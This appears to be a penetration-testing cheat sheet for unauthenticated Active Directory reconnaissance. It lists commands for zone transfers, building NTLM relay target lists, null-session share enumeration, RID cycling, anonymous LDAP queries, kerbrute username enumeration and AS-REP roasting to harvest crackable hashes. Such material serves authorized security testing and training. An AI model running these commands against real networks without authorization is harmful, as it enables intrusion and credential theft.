# Unauthenticated Recon

Map domain controllers, SMB signing, anonymous shares, LDAP RootDSE, and valid usernames before obtaining domain credentials.

---

## 1. DNS & DC Discovery

{% tabs %}
{% tab title="Linux" %}
```bash
# Discover DCs via SRV records
dig @<DC_IP> -t SRV _ldap._tcp.dc._msdcs.<DOMAIN>
dig @<DC_IP> -t SRV _kerberos._tcp.<DOMAIN>

# Attempt DNS zone transfer
dig @<DC_IP> axfr <DOMAIN>

# Reverse lookup sweep
dnsrecon -d <DOMAIN> -n <DC_IP> -t std
```
{% endtab %}
{% tab title="Windows" %}
```cmd
nslookup -type=SRV _ldap._tcp.dc._msdcs.<DOMAIN>
nltest /dclist:<DOMAIN_SHORT>
```
{% endtab %}
{% endtabs %}

---

## 2. SMB Signing, Null & Guest Sessions

{% tabs %}
{% tab title="Linux" %}
```bash
# Identify hosts with SMB signing disabled (NTLM relay targets)
nxc smb <TARGET_IP_OR_RANGE> --gen-relay-list relay_targets.txt

# Null & Guest session share enumeration
nxc smb <TARGET_IP> -u '' -p '' --shares
nxc smb <TARGET_IP> -u 'Guest' -p '' --shares

# Alternative: smbclient, smbmap, enum4linux-ng
smbclient -L //<TARGET_IP> -N
smbmap -H <TARGET_IP> -u 'Guest' -p ''
enum4linux-ng -A <TARGET_IP>

# Unauthenticated RID cycling (extracts domain users/groups if IPC$ null works)
nxc smb <DC_IP> -u '' -p '' --rid-brute
```
{% endtab %}
{% tab title="Windows" %}
```cmd
net view \\<TARGET_IP>
```
{% endtab %}
{% endtabs %}

---

## 3. Anonymous LDAP & RootDSE

Even when anonymous directory searches are blocked, `RootDSE` often leaks `defaultNamingContext`, `forestFunctionality`, `domainFunctionality`, and `dnsHostName`.

{% tabs %}
{% tab title="Linux" %}
```bash
# Query RootDSE (always test first)
ldapsearch -x -H ldap://<DC_IP> -s base namingContexts dnsHostName domainFunctionality

# Anonymous subtree search
ldapsearch -x -H ldap://<DC_IP> -b "<BASE_DN>" "(objectClass=*)"

# LDAPS without cert verification
LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://<DC_IP>:636 -b "<BASE_DN>" "(objectClass=*)"
```
{% endtab %}
{% tab title="Windows" %}
```powershell
$searcher = New-Object DirectoryServices.DirectorySearcher([ADSI]"LDAP://<DC_IP>/<BASE_DN>")
$searcher.Filter = "(objectClass=*)"
$searcher.FindAll()
```
{% endtab %}
{% endtabs %}

---

## 4. Kerberos Username Enumeration (No Lockout)

`kerbrute` sends `AS-REQ` frames without pre-auth; invalid usernames return `KDC_ERR_C_PRINCIPAL_UNKNOWN` without incrementing bad password counters.

```bash
kerbrute userenum --dc <DC_IP> -d <DOMAIN> users.txt -o valid_users.txt
```

{% hint style="success" %}
Once you have `valid_users.txt`, immediately test for **AS-REP Roasting** without credentials:
`impacket-GetNPUsers <DOMAIN>/ -usersfile valid_users.txt -dc-ip <DC_IP> -format hashcat`
{% endhint %}

